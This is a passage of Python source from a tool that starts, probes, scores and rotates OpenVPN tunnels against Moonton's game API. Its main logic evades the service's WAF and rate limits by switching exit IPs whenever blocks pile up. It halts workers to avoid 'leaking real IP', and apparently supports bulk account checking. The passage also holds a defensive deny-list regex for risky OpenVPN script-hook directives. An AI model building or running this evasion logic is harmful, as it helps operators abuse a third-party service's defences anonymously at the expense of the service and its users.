    async def _cleanup_win_ovpn_state(self):
        """Clean up leftover OpenVPN IP/routes if a previous process was force-killed."""
        if os.name != 'nt':
            return
        ps_cmd = (
            "Get-NetAdapter -Name 'OpenVPN*' -ErrorAction SilentlyContinue | "
            "Where-Object {$_.Status -ne 'Up'} | ForEach-Object { "
            "Remove-NetRoute -InterfaceIndex $_.ifIndex -DestinationPrefix '0.0.0.0/1','128.0.0.0/1' -Confirm:$false -ErrorAction SilentlyContinue; "
            "netsh interface ip set address $_.ifIndex dhcp | Out-Null "
            "}"
        )
        try:
            proc = await asyncio.create_subprocess_exec(
                'powershell', '-NoProfile', '-Command', ps_cmd,
                stdout=asyncio.subprocess.DEVNULL, stderr=asyncio.subprocess.DEVNULL,
            )
            await asyncio.wait_for(proc.wait(), timeout=5.0)
        except Exception:
            pass

    async def stop_ovpn(self):
        global _ovpn_pid
        p = self._ovpn_proc
        mgmt_port = self._ovpn_mgmt_port
        self._ovpn_proc = None
        self._ovpn_mgmt_port = 0
        had_force_kill = False
        if p is not None:
            try:
                if p.returncode is None:
                    if mgmt_port:
                        try:
                            reader, writer = await asyncio.wait_for(
                                asyncio.open_connection('127.0.0.1', mgmt_port), timeout=1.5
                            )
                            writer.write(b"signal SIGTERM\n")
                            await writer.drain()
                            writer.close()
                            try:
                                await writer.wait_closed()
                            except Exception:
                                pass
                            await asyncio.wait_for(p.wait(), timeout=3.5)
                        except Exception:
                            pass
                    if p.returncode is None:
                        had_force_kill = True
                        if os.name != 'nt':
                            try:
                                os.killpg(p.pid, signal.SIGTERM)
                            except Exception:
                                p.terminate()
                        else:
                            p.terminate()
                        try:
                            await asyncio.wait_for(p.wait(), timeout=3.0)
                        except asyncio.TimeoutError:
                            _kill_pid_tree(p.pid)
                            try:
                                await asyncio.wait_for(p.wait(), timeout=2.0)
                            except Exception:
                                pass
            except Exception:
                had_force_kill = True
                _kill_pid_tree(getattr(p, 'pid', None))
        _ovpn_pid = None
        if had_force_kill:
            await self._cleanup_win_ovpn_state()

    @staticmethod
    def _validate_ovpn_directives(cfg: str) -> None:
        if not cfg or not os.path.isfile(cfg):
            return
        _bad_dir = re.compile(
            r"^\s*-*(?:up|down|down-pre|route-up|route-pre-down|ipchange|tls-verify|"
            r"auth-user-pass-verify|client-connect|client-disconnect|learn-address|"
            r"plugin|script-security\s+[2-9])\b",
            re.I,
        )
        with open(cfg, "r", encoding="utf-8", errors="ignore") as fh:
            for ln in fh:
                s = ln.strip()
                if not s or s.startswith(("#", ";")):
                    continue
                if _bad_dir.match(s):
                    raise ValueError(f"Unsafe directive in .ovpn {os.path.basename(cfg)}: {s.split()[0]}")

    def _build_ovpn_cmd(self, cfg: str, mgmt_port: int = 0, is_win: bool | None = None) -> list[str]:
        self._validate_ovpn_directives(cfg)
        win = (os.name == 'nt') if is_win is None else bool(is_win)
        # ponytail: --ignore-unknown-option must precede --config so Linux OpenVPN skips Windows block-outside-dns
        cmd = [self.ovpn_bin or 'openvpn']
        if not win:
            cmd.extend([
                '--ignore-unknown-option', 'block-outside-dns',
                '--pull-filter', 'ignore', 'block-outside-dns',
                '--pull-filter', 'ignore', 'ifconfig-ipv6',
                '--pull-filter', 'ignore', 'route-ipv6',
                '--pull-filter', 'ignore', 'tun-ipv6',
            ])
        cmd.extend(['--config', cfg, '--script-security', '1', '--auth-nocache'])
        if mgmt_port:
            cmd.extend(['--management', '127.0.0.1', str(mgmt_port)])
        if win:
            if self.ovpn_disable_dco:
                cmd.append('--disable-dco')
            if self.ovpn_ignore_dns_block:
                cmd.extend(['--pull-filter', 'ignore', 'block-outside-dns'])
        auth_cfg = self.ovpn_auth_map.get(cfg, self.ovpn_auth)
        if auth_cfg:
            cmd.extend(['--auth-user-pass', os.path.abspath(auth_cfg)])
        return cmd

    @staticmethod
    def _ovpn_is_tcp(cfg: str) -> bool:
        return bool(re.search(r'[._-]tcp\.ovpn$', cfg or '', re.I))

    @staticmethod
    def _ovpn_group_key(cfg: str) -> str:
        bn = os.path.basename(cfg or '')
        return re.sub(r'[._-](udp|tcp)\.ovpn$', '', bn, flags=re.I)

    def _pick_next_ovpn(self) -> str:
        n = len(self.ovpn_files)
        now_t = time.monotonic()
        best_idx = self.ovpn_idx % n
        best_score = (2, 2, float('inf'), float('inf'))
        for off in range(n):
            idx = (self.ovpn_idx + off) % n
            cand = self.ovpn_files[idx]
            gk = self._ovpn_group_key(cand)
            cd = max(self.ovpn_cooldown_until.get(cand, 0.0), self.ovpn_cooldown_until.get(gk, 0.0))
            tcp_rank = 1 if self._ovpn_is_tcp(cand) else 0
            sc = (0 if cd <= now_t else 1, tcp_rank, -round(self.node_score(cand), 2), cd)
            if sc < best_score:
                best_score = sc
                best_idx = idx
        self.ovpn_idx = best_idx + 1
        return self.ovpn_files[best_idx]

    def _node_scores_path(self) -> str:
        return os.path.join(os.path.abspath(self.ovpn_dir or BASE), '.ovpn_node_scores.json')

    def _load_node_scores(self, ttl_s: float = 604800.0) -> dict:
        p = self._node_scores_path()
        try:
            if not os.path.isfile(p):
                return {}
            with open(p, encoding='utf-8') as f:
                raw = json.load(f)
            if not isinstance(raw, dict):
                return {}
            now_t = time.time()
            out = {}
            for k, v in raw.items():
                if not isinstance(v, dict):
                    continue
                try:
                    if (now_t - float(v.get('ts', 0))) <= ttl_s:
                        out[k] = v
                except (TypeError, ValueError):
                    continue
            return out
        except Exception:
            return {}

    def _save_node_scores(self):
        if not self.ovpn_dir:
            return
        try:
            p = self._node_scores_path()
            tmp = p + '.tmp'
            with open(tmp, 'w', encoding='utf-8') as f:
                json.dump(self.node_scores, f, indent=1)
            os.replace(tmp, p)
        except Exception:
            pass

    def node_score(self, cfg: str) -> float:
        gk = self._ovpn_group_key(cfg)
        rec = self.node_scores.get(gk)
        base = float(rec.get('score', 0.0)) if isinstance(rec, dict) else 0.0
        pen = float(self.ovpn_penalties.get(gk, 0)) * 0.6
        return round(base - pen, 3)

    def record_node_perf(self, cfg: str, rate: float, waf_ratio: float):
        if not cfg:
            return
        gk = self._ovpn_group_key(cfg)
        prev = self.node_scores.get(gk) if isinstance(self.node_scores.get(gk), dict) else {}
        runs = int(prev.get('runs', 0)) + 1
        prev_ewma = float(prev.get('rate_ewma', rate))
        rate_ewma = rate if runs == 1 else (0.65 * prev_ewma + 0.35 * rate)
        sample_score = rate_ewma - waf_ratio * 2.5
        prev_score = float(prev.get('score', sample_score))
        score = sample_score if runs == 1 else (0.6 * prev_score + 0.4 * sample_score)
        self.node_scores[gk] = {
            'rate_ewma': round(rate_ewma, 3),
            'score': round(score, 3),
            'waf_ewma': round(waf_ratio if runs == 1 else 0.7 * float(prev.get('waf_ewma', waf_ratio)) + 0.3 * waf_ratio, 3),
            'runs': runs,
            'ts': time.time(),
        }
        self._save_node_scores()

    def _penalize_current_ovpn(self):
        cfg = self.cur_ovpn_cfg
        if not cfg:
            return
        gk = self._ovpn_group_key(cfg)
        pen = self.ovpn_penalties.get(gk, 0) + 1
        self.ovpn_penalties[gk] = pen
        cd_until = time.monotonic() + min(1800.0, 180.0 * pen)
        self.ovpn_cooldown_until[cfg] = cd_until
        self.ovpn_cooldown_until[gk] = cd_until

    async def start_ovpn(self, cfg_override: str = '', timeout_s: float = 22.0, settle_s: float = 2.0) -> tuple[bool, str]:
        global _ovpn_pid
        await self.stop_ovpn()
        if not self.ovpn_bin or (not cfg_override and not self.ovpn_files):
            return False, 'no_ovpn_config'
        if cfg_override:
            cfg = cfg_override
        else:
            cfg = self._pick_next_ovpn()
        self.cur_ovpn_cfg = cfg
        if not os.path.isfile(cfg):
            return False, f"Missing config: {os.path.basename(cfg)}"
        mgmt_port = 0
        try:
            import socket
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
                s.bind(('127.0.0.1', 0))
                mgmt_port = s.getsockname()[1]
        except Exception:
            mgmt_port = 0
        cmd = self._build_ovpn_cmd(cfg, mgmt_port)
        kw = {
            'stdout': asyncio.subprocess.PIPE,
            'stderr': asyncio.subprocess.STDOUT,
            'cwd': os.path.dirname(os.path.abspath(cfg)) or None,
        }
        if os.name != 'nt':
            kw['start_new_session'] = True
        proc = await asyncio.create_subprocess_exec(*cmd, **kw)
        self._ovpn_proc = proc
        self._ovpn_mgmt_port = mgmt_port
        _ovpn_pid = proc.pid
        deadline = time.monotonic() + float(timeout_s)
        last_line = ''
        prev_line = ''
        ok = False
        while time.monotonic() < deadline:
            if proc.returncode is not None:
                break
            rem = max(0.2, deadline - time.monotonic())
            try:
                raw_ln = await asyncio.wait_for(proc.stdout.readline(), timeout=min(1.5, rem))
            except asyncio.TimeoutError:
                continue
            if not raw_ln:
                if proc.returncode is not None:
                    break
                continue
            ln = raw_ln.decode('utf-8', errors='ignore').strip()
            if ln:
                if 'use --help' in ln.lower() and prev_line:
                    last_line = f"{prev_line} | {ln}"
                else:
                    last_line = ln
                dbg(f"ovpn[{os.path.basename(cfg)}]: {ln[:90]}")
            low = ln.lower()
            if 'initialization sequence completed' in low:
                ok = True
                break
            if any(k in low for k in (
                'auth_failed', 'access is denied', 'cannot open tun',
                'operation not permitted', 'error: command failed', 'exiting due to fatal error',
            )):
                last_line = prev_line + " | " + ln if ('netsh:' in prev_line.lower() and prev_line) else ln
                break
            if ln:
                prev_line = ln
        if not ok:
            await self.stop_ovpn()
            if time.monotonic() >= deadline:
                return False, f"OpenVPN handshake timeout ({int(timeout_s)}s)"
            return False, last_line or f"OpenVPN failed to connect ({os.path.basename(cfg)})"
        # Drain stdout asynchronously so OpenVPN never blocks on full pipe buffer
        async def _drain():
            try:
                while proc.returncode is None and proc.stdout:
                    chunk = await proc.stdout.read(1024)
                    if not chunk:
                        break
            except Exception:
                pass
        _track_bg_task(_drain())
        if settle_s > 0:
            await asyncio.sleep(settle_s)
        if os.name == 'nt':
            try:
                p_dns = await asyncio.create_subprocess_exec(
                    'ipconfig', '/flushdns',
                    stdout=asyncio.subprocess.DEVNULL, stderr=asyncio.subprocess.DEVNULL,
                )
                await asyncio.wait_for(p_dns.wait(), timeout=2.0)
            except Exception:
                pass
        if not cfg_override:
            self.cur_ovpn_cfg = cfg
        return True, os.path.basename(cfg)

    async def _ensure_warp_off(self) -> bool:
        """Temporarily disconnect Cloudflare WARP so its interface metric & DNS do not hijack OpenVPN."""
        if getattr(self, '_warp_disconnected_by_us', False):
            return False
        wcli = _find_warp_cli()
        if not wcli:
            return False
        try:
            proc = await asyncio.create_subprocess_exec(
                wcli, 'status',
                stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.STDOUT,
            )
            out_b, _ = await asyncio.wait_for(proc.communicate(), timeout=5.0)
            out_s = (out_b or b'').decode('utf-8', errors='ignore').lower()
            if 'connected' in out_s and 'disconnected' not in out_s:
                p_out(f"{c(GOLD)}[*] Active Cloudflare WARP detected -> temporarily disconnecting to avoid OpenVPN conflict...{W}")
                p2 = await asyncio.create_subprocess_exec(
                    wcli, 'disconnect',
                    stdout=asyncio.subprocess.DEVNULL, stderr=asyncio.subprocess.DEVNULL,
                )
                await asyncio.wait_for(p2.wait(), timeout=8.0)
                await asyncio.sleep(2.0)
                self._warp_disconnected_by_us = True
                return True
        except Exception:
            pass
        return False

    async def restore_warp_if_needed(self):
        if not getattr(self, '_warp_disconnected_by_us', False):
            return
        self._warp_disconnected_by_us = False
        wcli = _find_warp_cli()
        if wcli:
            try:
                p2 = await asyncio.create_subprocess_exec(
                    wcli, 'connect',
                    stdout=asyncio.subprocess.DEVNULL, stderr=asyncio.subprocess.DEVNULL,
                )
                await asyncio.wait_for(p2.wait(), timeout=6.0)
                p_out(f"{c(GRAY)}[*] Cloudflare WARP reconnected ✓{W}")
            except Exception:
                pass

    def _ovpn_cache_path(self) -> str:
        return os.path.join(os.path.abspath(self.ovpn_dir or BASE), '.ovpn_probe_cache.json')

    @staticmethod
    def _ovpn_sig(cfg: str) -> list[int]:
        st = os.stat(cfg)
        return [int(getattr(st, 'st_mtime_ns', int(st.st_mtime * 1e9))), int(st.st_size)]

    def _load_probe_cache(self, ttl_s: float = 21600.0) -> dict:
        p = self._ovpn_cache_path()
        try:
            if not os.path.isfile(p):
                return {}
            with open(p, encoding='utf-8') as f:
                raw = json.load(f)
            if not isinstance(raw, dict):
                return {}
            now_t = time.time()
            return {
                k: v for k, v in raw.items()
                if isinstance(v, dict) and (now_t - float(v.get('ts', 0))) <= ttl_s
            }
        except Exception:
            return {}

    def _save_probe_cache(self, cache: dict):
        try:
            p = self._ovpn_cache_path()
            tmp = p + '.tmp'
            with open(tmp, 'w', encoding='utf-8') as f:
                json.dump(cache, f, indent=1)
            os.replace(tmp, p)
        except Exception:
            pass

    async def probe_ovpns(self, use_cache: bool = True, cache_ttl_s: float = 21600.0) -> list[str]:
        """Test all .ovpn files against Moonton API (6h cache + fast settle + parallel IP check, drop failures, sort fastest)."""
        if not self.ovpn_files:
            return []
        if os.name == 'nt':
            try:
                import ctypes
                if not ctypes.windll.shell32.IsUserAnAdmin():
                    p_out(f"{c(RED)}[!] OpenVPN CLI on Windows requires PowerShell Run as Administrator (netsh/TUN).{W}")
                    return []
            except Exception:
                pass
        await self._ensure_warp_off()
        await self._preserve_linux_vps_routes()
        await self._cleanup_win_ovpn_state()
        total = len(self.ovpn_files)
        cache = self._load_probe_cache(cache_ttl_s)
        if use_cache:
            _meta = cache.get('__meta__')
            if isinstance(_meta, dict):
                if _meta.get('dco_off'):
                    self.ovpn_disable_dco = True
                if _meta.get('no_dns_blk'):
                    self.ovpn_ignore_dns_block = True
        live: list[tuple[int, str, str]] = []
        to_probe: list[str] = []
        cached_drops = 0

        for cfg in self.ovpn_files:
            name = os.path.basename(cfg)
            ent = cache.get(name) if use_cache else None
            try:
                sig = self._ovpn_sig(cfg)
            except OSError:
                continue
            if ent and ent.get('sig') == sig:
                if ent.get('ok'):
                    ip_v = ent.get('ip', '')
                    live.append((int(ent.get('ms', 999)), cfg, f" IP:{ip_v}" if ip_v else ''))
                else:
                    cached_drops += 1
            else:
                to_probe.append(cfg)

        if use_cache and (live or cached_drops):
            p_out(f"{c(CYAN)}[*] .ovpn cache (<6h): {len(live)} OK, {cached_drops} DROP | need probe: {len(to_probe)}/{total}{W}")
        if to_probe:
            p_out(f"{c(CYAN)}[*] Testing {len(to_probe)} OpenVPN configs against Moonton API (fast mode)...{W}")
            if self.ip_check and self.host_real_ip == 'unknown':
                self.host_real_ip = await fetch_public_ip(timeout_s=2.5)

        fatal_perm = False
        win_diag_tries = 0
        # ponytail: sequential TUN probes (OS single-default-route constraint); use 0.25s settle + parallel Moonton/IP check + 6h cache
        for idx, cfg in enumerate(to_probe, 1):
            name = os.path.basename(cfg)
            ok_tun, tun_msg = await self.start_ovpn(cfg_override=cfg, timeout_s=9.0, settle_s=0.25)
            if not ok_tun:
                low_m = tun_msg.lower()
                if os.name == 'nt' and (not self.ovpn_disable_dco) and ('netsh:' in low_m or 'command failed' in low_m):
                    p_out(f" {c(GOLD)}[*] {name} netsh/DCO failed -> trying TAP (--disable-dco)...{W}")
                    self.ovpn_disable_dco = True
                    ok_tun, tun_msg = await self.start_ovpn(cfg_override=cfg, timeout_s=9.0, settle_s=0.25)
                    low_m = tun_msg.lower()
                if not ok_tun:
                    p_out(f" {c(RED)}[DROP]{W} [{idx:>2}/{len(to_probe)}] {name} -> {c(GOLD)}{tun_msg[:58]}{W}")
                    if any(k in low_m for k in ('access is denied', 'operation not permitted', 'auth_failed', 'cannot open tun')):
                        fatal_perm = True
                        if os.name == 'nt' and 'auth_failed' not in low_m:
                            p_out(f" {c(GOLD)}[!] Windows tip: run terminal as Administrator so OpenVPN can create TUN.{W}")
                        elif os.name != 'nt' and 'auth_failed' not in low_m:
                            is_root = hasattr(os, 'geteuid') and os.geteuid() == 0
                            if is_root and ('cannot open tun' in low_m or 'no such file' in low_m):
                                p_out(f" {c(GOLD)}[!] Proxmox/LXC tip: /dev/net/tun is not enabled on host; add device passthrough on host node.{W}")
                            elif not is_root:
                                p_out(f" {c(GOLD)}[!] Linux tip: run the script with sudo.{W}")
                        break
                    try:
                        cache[name] = {'sig': self._ovpn_sig(cfg), 'ts': time.time(), 'ok': False, 'reason': tun_msg[:40]}
                        self._save_probe_cache(cache)
                    except OSError:
                        pass
                    continue

            async def _probe_pair():
                if self.ip_check:
                    ip_res = await fetch_public_ip(timeout_s=2.5)
                    if ip_res == 'unknown' or (self.host_real_ip != 'unknown' and ip_res == self.host_real_ip):
                        return (False, f"No VPN IP change ({ip_res})", 99999), ip_res
                    return await _probe_direct_moonton_ms(timeout_s=4.0), ip_res
                return await _probe_direct_moonton_ms(timeout_s=4.0), 'unknown'

            (ok_mt, mt_reason, ms), ip_val = await _probe_pair()
            if (not ok_mt) and ('405' not in mt_reason):
                await asyncio.sleep(0.6)
                (ok_mt, mt_reason, ms), ip_val2 = await _probe_pair()
                if ip_val == 'unknown' and ip_val2 != 'unknown':
                    ip_val = ip_val2

            if (not ok_mt) and os.name == 'nt' and win_diag_tries < 2:
                win_diag_tries += 1
                dco_was_forced = self.ovpn_disable_dco
                await self.stop_ovpn()
                if not dco_was_forced:
                    p_out(f" {c(GOLD)}[*] {name} connected but unreachable ({mt_reason}) -> trying TAP fallback (--disable-dco)...{W}")
                    self.ovpn_disable_dco = True
                    ok2, _ = await self.start_ovpn(cfg_override=cfg, timeout_s=9.0, settle_s=0.5)
                    if ok2:
                        (ok_mt, mt_reason, ms), ip_val = await _probe_pair()
                if ok_mt and not dco_was_forced:
                    p_out(f" {c(GREEN)}[*] TAP mode (--disable-dco) reached Moonton API! ✓{W}")
                else:
                    await self.stop_ovpn()
                    p_out(f" {c(GOLD)}[*] Still failing -> trying block-outside-dns bypass...{W}")
                    self.ovpn_ignore_dns_block = True
                    ok3, _ = await self.start_ovpn(cfg_override=cfg, timeout_s=9.0, settle_s=0.5)
                    if ok3:
                        (ok_mt, mt_reason, ms), ip_val = await _probe_pair()
                    if ok_mt:
                        p_out(f" {c(GREEN)}[*] block-outside-dns bypass mode succeeded! ✓{W}")
                    else:
                        if ok3:
                            raw_ip_chk = await fetch_public_ip(timeout_s=3.0)
                            p_out(f" {c(GOLD)}[DIAG] Exit IP check while tunnel active: {raw_ip_chk}{W}")
                        self.ovpn_disable_dco = dco_was_forced
                        self.ovpn_ignore_dns_block = False

            ip_str = f" IP:{ip_val}" if (ok_mt and ip_val != 'unknown') else ''
            await self.stop_ovpn()
            try:
                cache[name] = {
                    'sig': self._ovpn_sig(cfg), 'ts': time.time(),
                    'ok': bool(ok_mt), 'ms': int(ms),
                    'ip': '' if ip_val == 'unknown' else ip_val,
                }
                self._save_probe_cache(cache)
            except OSError:
                pass
            if ok_mt:
                live.append((ms, cfg, ip_str))
                p_out(f" {c(GREEN)}[ OK ]{W} [{idx:>2}/{len(to_probe)}] {name} -> {ms}ms{ip_str}")
            else:
                p_out(f" {c(RED)}[DROP]{W} [{idx:>2}/{len(to_probe)}] {name} -> {c(GOLD)}{mt_reason}{W}")

        await self.stop_ovpn()
        if os.name == 'nt' and not fatal_perm:
            try:
                cache['__meta__'] = {
                    'ts': time.time(),
                    'dco_off': bool(self.ovpn_disable_dco),
                    'no_dns_blk': bool(self.ovpn_ignore_dns_block),
                }
                self._save_probe_cache(cache)
            except Exception:
                pass
        if fatal_perm or not live:
            self.ovpn_files = []
            return []
        live.sort(key=lambda x: x[0] + (400 if self._ovpn_is_tcp(x[1]) else 0) - min(80, int(self.node_score(x[1]) * 20)))
        self.ovpn_files = [cfg for _, cfg, _ in live]
        self.ovpn_idx = 0
        p_out(f" {c(GREEN)}[ OK ]{W} {len(live)}/{total} OpenVPN passed Moonton API test (fastest: {os.path.basename(live[0][1])} {live[0][0]}ms)")
        return self.ovpn_files

    def _drop_probe_cache_entry(self, cfg_name: str):
        if not cfg_name:
            return
        cache = self._load_probe_cache()
        if cfg_name in cache:
            cache.pop(cfg_name, None)
            self._save_probe_cache(cache)

    async def start_initial_ovpn(self, stats_dict: dict) -> bool:
        if not self.ovpn_files:
            return True
        await self._ensure_warp_off()
        await self._preserve_linux_vps_routes()
        await self._cleanup_win_ovpn_state()
        if self.ip_check and self.host_real_ip == 'unknown':
            self.host_real_ip = await fetch_public_ip(timeout_s=2.5)
        if not _TUI_ACTIVE:
            p_out(f"{c(CYAN)}[*] Connecting fastest OpenVPN ({os.path.basename(self.ovpn_files[0])})...{W}")
        for _ in range(min(10, len(self.ovpn_files))):
            cur_cfg = self._pick_next_ovpn()
            cur_cfg_name = os.path.basename(cur_cfg)
            ok, info = await self.start_ovpn(cfg_override=cur_cfg, timeout_s=12.0)
            if (not ok) and os.name == 'nt' and (not self.ovpn_disable_dco) and ('netsh:' in info.lower() or 'command failed' in info.lower()):
                p_out(f"{c(GOLD)}[*] {cur_cfg_name} netsh/DCO failed -> trying TAP fallback (--disable-dco)...{W}")
                self.ovpn_disable_dco = True
                ok, info = await self.start_ovpn(cfg_override=cur_cfg, timeout_s=12.0)
            if ok:
                new_ip = await fetch_public_ip(timeout_s=3.0) if self.ip_check else 'unknown'
                if self.ip_check and (new_ip == 'unknown' or (self.host_real_ip != 'unknown' and new_ip == self.host_real_ip)):
                    p_out(f"{c(GOLD)}[!] OpenVPN {info} did not change exit IP ({new_ip}), trying next...{W}")
                    self._penalize_current_ovpn()
                    self._drop_probe_cache_entry(cur_cfg_name)
                    await self.stop_ovpn()
                    continue
                ok_mt, mt_reason, ms = await _probe_direct_moonton_ms(timeout_s=6.0)
                if ok_mt:
                    self.ovpn_started = True
                    if new_ip != 'unknown':
                        self.current_ip = new_ip
                    stats_dict['proxy_label'] = self.label()
                    _PERF.resume()
                    if not _TUI_ACTIVE:
                        p_out(f"{c(GREEN)}[*] OpenVPN connected [{info}] {ms}ms (IP: {self.current_ip}) ✓{W}")
                    return True
                p_out(f"{c(GOLD)}[!] OpenVPN {info} could not reach Moonton API ({mt_reason}), trying next...{W}")
                self._penalize_current_ovpn()
                self._drop_probe_cache_entry(cur_cfg_name)
                await self.stop_ovpn()
            else:
                p_out(f"{c(RED)}[!] OpenVPN failed to start: {info}{W}")
                low_i = info.lower()
                if os.name == 'nt' and any(k in low_i for k in ('denied', 'tun', 'tap', 'route', 'privileg')):
                    p_out(f"{c(GOLD)}[!] Windows tip: run terminal as Administrator so OpenVPN can create a TUN interface.{W}")
                    return False
                elif os.name != 'nt' and any(k in low_i for k in ('permitted', 'tun', 'permission', 'no such file')):
                    is_root = hasattr(os, 'geteuid') and os.geteuid() == 0
                    if is_root:
                        p_out(f"{c(GOLD)}[!] Proxmox/LXC tip: /dev/net/tun is not enabled on host; add device passthrough on host node.{W}")
                    else:
                        p_out(f"{c(GOLD)}[!] Linux tip: run with sudo for TUN interface.{W}")
                    return False
                self._penalize_current_ovpn()
                self._drop_probe_cache_entry(cur_cfg_name)
        return False

    def record_ok(self):
        self.consec_waf_rate = 0
        self._recent_outcomes.append(True)
        if self.cur_ovpn_cfg and len(self._recent_outcomes) == self._recent_outcomes.maxlen and all(self._recent_outcomes):
            gk = self._ovpn_group_key(self.cur_ovpn_cfg)
            if self.ovpn_penalties.get(gk, 0) > 0:
                self.ovpn_penalties[gk] -= 1

    def _waf_tripped(self) -> bool:
        if self.consec_waf_rate >= self.waf_threshold:
            return True
        return len(self._recent_outcomes) >= 14 and self._recent_outcomes.count(False) >= 10

    def should_rotate_proactive(self, checked: int) -> bool:
        return self.rotate_every > 0 and (checked - self.last_rotate_checked) >= self.rotate_every

    def label(self) -> str:
        if self.ip_check and self.current_ip and self.current_ip != 'unknown':
            return f"VPN · {self.current_ip}"
        return "VPN · Direct"

    async def ensure_ovpn_alive(self, browser_state: dict | None, stats_dict: dict) -> bool:
        if self.ovpn_failed:
            raise RuntimeError("OpenVPN rotation failed - stopping worker to protect IP")
        if not (self.ovpn_files and self.ovpn_started):
            return True
        if self.rotating or not self.gate.is_set():
            try:
                await asyncio.wait_for(self.gate.wait(), timeout=320.0)
            except asyncio.TimeoutError:
                pass
            if self.ovpn_failed:
                raise RuntimeError("OpenVPN rotation failed - stopping worker to protect IP")
        if self._ovpn_proc is None or self._ovpn_proc.returncode is not None:
            _LIVE_LOGS.append(f" {c(RED)}!{W}  {c(RED)}OpenVPN disconnected mid-run -> emergency rotate...{W}")
            await self.coordinate('ovpn_drop', self.epoch, browser_state, stats_dict)
            if self.ovpn_failed:
                raise RuntimeError("OpenVPN rotation failed - stopping worker to protect IP")
        return True

    async def on_waf_or_rate(self, seen_epoch: int, reason: str, browser_state: dict | None, stats_dict: dict) -> bool:
        if self.ovpn_failed:
            raise RuntimeError("OpenVPN rotation failed - stopping worker to protect IP")
        if seen_epoch != self.epoch:
            if self.rotating or not self.gate.is_set():
                try:
                    await asyncio.wait_for(self.gate.wait(), timeout=320.0)
                except asyncio.TimeoutError:
                    pass
                if self.ovpn_failed:
                    raise RuntimeError("OpenVPN rotation failed - stopping worker to protect IP")
            return True
        if self.rotating:
            try:
                await asyncio.wait_for(self.gate.wait(), timeout=320.0)
            except asyncio.TimeoutError:
                pass
            if self.ovpn_failed:
                raise RuntimeError("OpenVPN rotation failed - stopping worker to protect IP")
            return True
        self.consec_waf_rate += 1
        self._recent_outcomes.append(False)
        if not self._waf_tripped():
            return False
        return await self.coordinate(f"waf:{reason}", seen_epoch, browser_state, stats_dict)

    async def coordinate(self, trigger: str, seen_epoch: int, browser_state: dict | None, stats_dict: dict) -> bool:
        async with self.lock:
            if self.ovpn_failed:
                raise RuntimeError("OpenVPN rotation failed - stopping worker to protect IP")
            if seen_epoch != self.epoch:
                return True
            if not trigger.startswith(('proactive', 'ovpn_drop', 'slow:')) and not self._waf_tripped():
                return False
            self.rotating = True
            self.gate.clear()
            prev_status = stats_dict.get('status', 'RUNNING')
            stats_dict['status'] = 'WAF_WAIT'
            old_ip = self.current_ip
            _LIVE_LOGS.append(f" {c(GOLD)}!{W}  {c(GOLD)}VPN {trigger}: pause workers...{W}")
            render_dashboard(force=True)
            cmd_ok = True
            ip_changed = True
            try:
                if self.ovpn_files:
                    if self.cur_ovpn_cfg:
                        n_rate, n_waf, n_el = _PERF.current_node_summary()
                        if n_el >= 8.0:
                            self.record_node_perf(self.cur_ovpn_cfg, n_rate, n_waf)
                    if trigger.startswith(('waf:', 'slow:', 'ovpn_drop')):
                        self._penalize_current_ovpn()
                    cmd_ok = False
                    last_ov_err = ''
                    for _ov_try in range(len(self.ovpn_files)):
                        nxt_cfg = self._pick_next_ovpn()
                        nxt_name = os.path.basename(nxt_cfg)
                        nxt_idx = self.ovpn_files.index(nxt_cfg) + 1 if nxt_cfg in self.ovpn_files else ((_ov_try % len(self.ovpn_files)) + 1)
                        if not _TUI_ACTIVE:
                            p_out(f"\n{c(GOLD)}[*] VPN {trigger}: rotating OpenVPN #{nxt_idx}/{len(self.ovpn_files)} ({nxt_name})...{W}")
                        else:
                            _LIVE_LOGS.append(f" {c(GOLD)}!{W}  {c(GOLD)}OVPN #{nxt_idx}: {nxt_name[:26]}{W}")
                            render_dashboard(force=True)
                        ok_s, info_s = await self.start_ovpn(cfg_override=nxt_cfg)
                        if not ok_s:
                            last_ov_err = info_s
                            self._penalize_current_ovpn()
                            if not _TUI_ACTIVE:
                                p_out(f"{c(RED)}[!] OpenVPN rotation failed: {info_s}{W}")
                            else:
                                _LIVE_LOGS.append(f" {c(RED)}!{W}  {c(RED)}OVPN err: {info_s[:28]}{W}")
                            continue
                        new_ip = await fetch_public_ip(timeout_s=3.0) if self.ip_check else 'unknown'
                        if self.ip_check and (new_ip == 'unknown' or (self.host_real_ip != 'unknown' and new_ip == self.host_real_ip)):
                            last_ov_err = f"no IP change ({new_ip})"
                            self._penalize_current_ovpn()
                            await self.stop_ovpn()
                            continue
                        ok_mt, mt_reason, _ = await _probe_direct_moonton_ms(timeout_s=6.0)
                        if ok_mt:
                            cmd_ok = True
                            if new_ip != 'unknown':
                                self.current_ip = new_ip
                            break
                        last_ov_err = mt_reason
                        if not _TUI_ACTIVE:
                            p_out(f"{c(GOLD)}[!] OpenVPN {info_s} failed to reach Moonton API ({mt_reason}), switching to next config...{W}")
                        else:
                            _LIVE_LOGS.append(f" {c(GOLD)}!{W}  {c(GOLD)}OVPN drop: {mt_reason[:24]}{W}")
                        self._penalize_current_ovpn()
                        await self.stop_ovpn()
                    if not cmd_ok:
                        self.ovpn_failed = True
                        self.epoch += 1
                        raise RuntimeError(f"All OpenVPN rotations failed ({last_ov_err[:50]}) - stopped to prevent leaking real IP")
                elif self.vpn_cmd:
                    if not _TUI_ACTIVE:
                        p_out(f"\n{c(GOLD)}[*] VPN {trigger}: running --vpn-cmd...{W}")
                    kw = {'stdout': asyncio.subprocess.PIPE, 'stderr': asyncio.subprocess.PIPE}
                    if os.name != 'nt':
                        kw['start_new_session'] = True
                    proc = await asyncio.create_subprocess_shell(self.vpn_cmd, **kw)
                    try:
                        _, err_b = await asyncio.wait_for(proc.communicate(), timeout=45.0)
                        if proc.returncode != 0:
                            cmd_ok = False
                            err_s = (err_b or b'').decode('utf-8', errors='ignore').strip()[:80]
                            dbg(f"--vpn-cmd exit {proc.returncode}: {err_s}")
                            if not _TUI_ACTIVE:
                                p_out(f"{c(RED)}[!] --vpn-cmd exit {proc.returncode}: {err_s}{W}")
                    except asyncio.TimeoutError:
                        cmd_ok = False
                        _kill_pid_tree(proc.pid)
                        try:
                            await asyncio.wait_for(proc.wait(), timeout=3.0)
                        except Exception:
                            pass
                        if not _TUI_ACTIVE:
                            p_out(f"{c(RED)}[!] --vpn-cmd timeout 45s{W}")
                    await asyncio.sleep(2.0)
                    if not cmd_ok:
                        self.ovpn_failed = True
                        self.epoch += 1
                        raise RuntimeError("--vpn-cmd rotation failed - stopping to protect real IP")
                    if self.ip_check:
